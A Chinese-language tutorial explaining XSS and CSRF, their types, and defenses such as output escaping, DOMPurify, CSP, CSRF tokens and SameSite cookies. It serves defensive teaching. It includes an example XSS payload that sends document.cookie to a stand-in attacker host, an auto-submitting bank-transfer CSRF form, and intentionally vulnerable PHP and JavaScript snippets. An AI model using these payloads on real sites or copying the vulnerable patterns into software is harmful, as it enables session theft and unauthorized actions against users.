---
title: XSS 与 CSRF：原理、危害与防御
slug: xss-and-csrf
date: 2026-12-15
description: XSS 是注入脚本，CSRF 是借用身份发请求。两者防御完全不同：输出转义与 CSP、Token 与 SameSite。
category: 信息安全
tags: [XSS, CSRF, Web安全]
seeAlso: [sql-injection, cors-explained, browser-security-sop-csp, jwt-attacks-and-best-practice]
aliases: [XSS, CSRF, 跨站脚本, 跨站请求伪造]
---

两个常被并列提起的漏洞，本质完全不同：一个让攻击者的脚本在受害者的页面里跑起来，一个只是借用户的浏览器发出请求而读不到响应。前者是注入问题，后者是身份凭证问题，所以两者的防御手段几乎不通用。这篇用可运行的最小示例分辨三类跨站脚本，再讲按上下文转义、CSP、Token 与 SameSite 各自挡住什么，末尾附一份排查清单。

## 一句话分清

**XSS（跨站脚本）**：攻击者让**你的页面执行他的 JavaScript**。危害是窃取 Cookie、伪造请求、篡改页面内容。
**CSRF（跨站请求伪造）**：攻击者让**用户的浏览器替你发请求**，但他看不到响应。危害是借用户之手执行敏感操作。

本质区别：XSS 利用了"用户信任网站"，CSRF 利用了"网站信任用户浏览器带来的凭证"。所以 XSS 是**注入问题**，CSRF 是**身份凭证问题**。

判断一段代码属于哪一类，看攻击者控制了什么：他控制的是**页面内容**，就是 XSS；他控制的只是**请求时机**，页面内容他改不了，就是 CSRF。

## XSS 的三种类型

| 类型 | 数据流向 | 持久性 | 典型入口 |
|---|---|---|---|
| 反射型 | 请求参数 → 响应页面 | 不持久 | 搜索结果页、错误提示页 |
| 存储型 | 请求参数 → 数据库 → 其他用户页面 | 持久 | 评论、昵称、留言板 |
| DOM 型 | 前端 JS 读取 `location` 等源 → 写入 DOM | 不持久 | `innerHTML`、`document.write` |

存储型最危险：一个用户在评论区提交脚本，所有访问该页面的用户都会中招。

### 反射型示例

```php
<?php
// 危险：直接把参数拼进 HTML
echo "您搜索的内容：" . $_GET['q'];
?>
```

访问 `?q=<script>fetch('https://evil.example/steal?c='+document.cookie)</script>`，脚本就会在页面里执行。

### DOM 型示例

```js
// 危险：直接拼接不可信数据到 HTML
const name = new URLSearchParams(location.search).get('name');
document.getElementById('greeting').innerHTML = '你好，' + name;
```

这里的漏洞发生在浏览器端，服务端看到的请求完全正常，所以只在服务端做转义是不够的。

## XSS 的防御

**1. 按输出上下文转义。** 这是根本手段。同一个字符串，输出到 HTML 正文、属性、JS 字符串、URL 里，需要的转义规则完全不同。

```java
// 后端用成熟的转义库，不要自己写
String safe = org.owasp.encoder.Encode.forHtml(userInput);        // HTML 正文
String attr = org.owasp.encoder.Encode.forHtmlAttribute(userInput); // HTML 属性
String js   = org.owasp.encoder.Encode.forJavaScript(userInput);  // JS 字符串
```

**2. 富文本用白名单净化。** 如果业务确实需要允许部分 HTML（比如评论支持加粗），用 DOMPurify 这类库按白名单过滤标签和属性，而不是用正则黑名单过滤 `<script>`。黑名单永远有绕过方式（`<img onerror>`、`<svg onload>`、各种编码变形）。

```js
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(userHtml, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
  ALLOWED_ATTR: [],
});
el.innerHTML = clean;
```

**3. 部署 CSP。** 内容安全策略让浏览器只执行指定来源的脚本。它是兜底，不是替代转义。

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'
```

注意 `script-src 'unsafe-inline'` 会让 CSP 形同虚设；用了大量内联脚本的老项目迁移 CSP 成本很高，可以用 nonce 逐步过渡。

**4. Cookie 加 HttpOnly。** 即使页面被注入脚本，`HttpOnly` 的 Cookie 也无法被 `document.cookie` 读取。它降低的是危害，不是漏洞本身——攻击者依然可以用脚本伪造请求、篡改页面。

**5. 敏感数据放内存，别落 localStorage。** 令牌存在 `localStorage` 里，任何一次 XSS 都能把它读走并带出站外。相对安全的做法是会话凭证只放在 `HttpOnly` Cookie 里，配合 CSRF 防护。

## CSRF 的攻击过程

前提条件：用户已在目标站点登录，浏览器会自动携带 Cookie。

1. 用户登录 `bank.example`，拿到会话 Cookie。
2. 用户在另一个标签页打开了 `evil.example`。
3. 该页面里有一个自动提交的表单：
   ```html
   <form action="https://bank.example/transfer" method="POST">
     <input name="to" value="attacker">
     <input name="amount" value="10000">
   </form>
   <script>document.forms[0].submit()</script>
   ```
4. 浏览器向 `bank.example` 发请求，**自动带上会话 Cookie**，服务端认为这是合法请求。

关键点：攻击者发不出请求的响应内容（同源策略限制），但请求本身已经生效了。所以 CSRF 通常用于"写操作"，而不是窃取数据。

## CSRF 的防御

**1. CSRF Token。** 服务端生成与用户会话绑定的随机 token，存在 session 或独立的 Cookie 里，要求每个写请求都带上（表单隐藏字段或 `X-CSRF-Token` 头）。攻击者跨站发请求时拿不到这个 token，请求被拒。

```java
// Spring Security 默认开启 CSRF 防护
http.csrf(csrf -> csrf
    .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()));
```

坑：前后端分离项目里，token 放在 Cookie 中时，需要保证这个 Cookie 是 `SameSite=Lax/Strict` 且接口不接受 GET 写操作。

**2. SameSite Cookie。** 让浏览器在跨站请求时不发送 Cookie。

```text
Set-Cookie: sessionid=abc; HttpOnly; Secure; SameSite=Lax; Path=/
```

`SameSite=Strict` 最安全但会影响从外站跳转过来的登录态；`Lax` 是主流默认值，允许顶级导航的 GET 携带 Cookie，POST 不携带。

**3. 校验 Origin / Referer。** 写请求检查 `Origin` 头是否在白名单内。简单有效，但依赖浏览器行为，不能单独作为唯一防线。

**4. 敏感操作二次验证。** 转账、改密码这类操作要求输入密码或短信验证码，攻击者无法完成。

**5. 不使用 URL 参数传递状态变更。** `GET /delete?id=123` 这类接口只要被诱导点击图片链接就能触发，应该全部改成 POST 并加 Token 校验。

## 两者的交集

XSS 和 CSRF 并非无关。**XSS 可以绕过 CSRF 防护**——脚本运行在同源页面里，能读到 CSRF Token，也能直接调接口。反过来，CSRF 通常拿不到 Token 但也无法读取响应。

所以优先级很清楚：**先解决 XSS，CSRF 防护才有意义**。一个存在存储型 XSS 的站点，加再多 CSRF Token 也没用。

## 几个常被忽略的坑

**在输入时过滤而不是输出时转义。** 很多人习惯在入库前把 `<script>` 删掉，结果数据被污染了（用户昵称里本来就有尖括号），而且换个输出位置（比如拼进 `href`）照样出问题。正确做法是原样存储，输出时按上下文转义。

**只转义了 HTML 正文，忘了属性。** `<a href="/user?name=xxx">` 里的 `xxx` 如果没做 URL 编码，注入 `"` 就能闭合属性，进而注入 `onmouseover` 事件。

**JavaScript 里拼数据。** 前端用字符串拼接生成 HTML 模板，即使数据来自"可信"接口也可能被污染（存储型 XSS 的典型路径）。现代框架里优先用文本节点绑定，实在要拼就用 `textContent` 而不是 `innerHTML`。

**CSRF 只保护了表单，没保护接口。** 如果写接口接受 `Content-Type: text/plain` 的 POST，攻击者可以用普通表单绕过预检（preflight），不触发 CORS 检查。所以接口层要校验 `Content-Type` 与 Token，而不是指望浏览器帮你拦住。

**登录接口本身也是 CSRF 目标。** 攻击者可以让用户登录到攻击者的账号（Login CSRF），之后用户的操作都记录在攻击者账号下，信息泄露得很隐蔽。所以登录接口同样需要 Token 或者校验 Origin。

## 检查清单

- 所有用户输入在**输出时**按上下文转义，而不是在输入时统一过滤。
- 富文本用白名单净化库，禁用 `on*` 事件属性和 `javascript:` 协议。
- 部署 CSP，至少设置 `default-src 'self'`。
- 会话 Cookie 加 `HttpOnly`、`Secure`、`SameSite`。
- 所有写接口强制 CSRF Token 校验，并拒绝 GET 请求执行写操作。
- 前端框架的默认防护要了解：React 的 JSX 默认转义，但 `dangerouslySetInnerHTML` 会绕过；Vue 的 `v-html` 同理。

## 参考资料

- OWASP · Cross Site Scripting Prevention Cheat Sheet
- OWASP · Cross-Site Request Forgery Prevention Cheat Sheet
- MDN Web Docs：Content Security Policy (CSP)
- RFC 6265bis · Cookies: HTTP State Management Mechanism（SameSite 属性）
